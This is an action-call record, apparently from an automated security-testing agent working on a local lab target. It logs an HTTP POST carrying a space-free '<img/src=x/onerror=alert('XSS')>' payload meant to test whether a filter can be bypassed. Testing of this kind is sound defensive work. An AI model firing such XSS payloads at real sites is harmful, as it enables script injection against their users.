# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证无空格 HTML 事件 payload 是否绕过标签/事件过滤","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"solution=\u003cimg/src=x/onerror=alert('XSS')\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32794/page"},"identifier":"post_no_space_img_onerror_payload","next_movements":[]}
```

